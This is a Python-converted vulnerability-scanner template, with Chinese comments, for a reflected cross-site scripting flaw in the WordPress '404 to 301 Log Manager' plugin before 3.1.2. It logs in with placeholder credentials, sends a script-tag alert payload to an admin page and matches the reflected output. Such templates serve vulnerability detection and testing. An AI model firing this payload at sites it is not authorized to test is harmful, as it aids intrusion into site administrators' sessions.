# -*- coding: utf-8 -*-
# POC: WordPress 404 to 301 Log Manager <3.1.2 - Cross-Site Scripting  [severity: medium]
# 源文件: 404-to-301-xss.yaml  (由 poc2py.py 从 YAML 精确转换, 1:1 镜像)
# Python 脚本 POC: vuln5.py 加载器 exec 后提取模块级 POC 字典, 语义与 YAML 完全一致
# 5 要素: info(名称/等级) / http[].method|path(目标) / payloads(载荷) /
#          http[].matchers(状态码/返回信息) / extractors(指纹提取)
POC = {'id': '404-to-301-xss',
 'info': {'name': 'WordPress 404 to 301 Log Manager <3.1.2 - Cross-Site Scripting',
          'author': 'Akincibor',
          'severity': 'medium',
          'description': 'WordPress 404 to 301 Log Manager 3.1.2 does not escape some URLs before '
                         'outputting them back in attributes, leading to reflected cross-site '
                         'scripting.',
          'reference': ['https://wpscan.com/vulnerability/4a310b4f-79fa-4b74-93f8-e4522921abe1',
                        'https://wordpress.org/plugins/404-to-301'],
          'classification': {'cvss-metrics': 'CVSS:3.1/AV:N/AC:L/PR:L/UI:R/S:C/C:L/I:L/A:N',
                             'cvss-score': 5.4,
                             'cwe-id': 'CWE-80'},
          'metadata': {'max-request': 2},
          'tags': 'wpscan,wp-plugin,xss,wp,wordpress,authenticated'},
 'http': [{'raw': ['POST /wp-login.php HTTP/1.1\n'
                   'Host: {{Hostname}}\n'
                   'Origin: {{RootURL}}\n'
                   'Content-Type: application/x-www-form-urlencoded\n'
                   'Cookie: wordpress_test_cookie=WP%20Cookie%20check\n'
                   '\n'
                   'log={{username}}&pwd={{password}}&wp-submit=Log+In&testcookie=1\n',
                   'GET /wp-admin/admin.php?page=jj4t3-logs&a"><script>alert(1)</script> HTTP/1.1\n'
                   'Host: {{Hostname}}\n'],
           'matchers-condition': 'and',
           'matchers': [{'type': 'word',
                         'part': 'body',
                         'words': ['"><script>alert(1)</script>', '404 Error Logs'],
                         'condition': 'and'},
                        {'type': 'word', 'part': 'header', 'words': ['text/html']},
                        {'type': 'status', 'status': [200]}]}]}
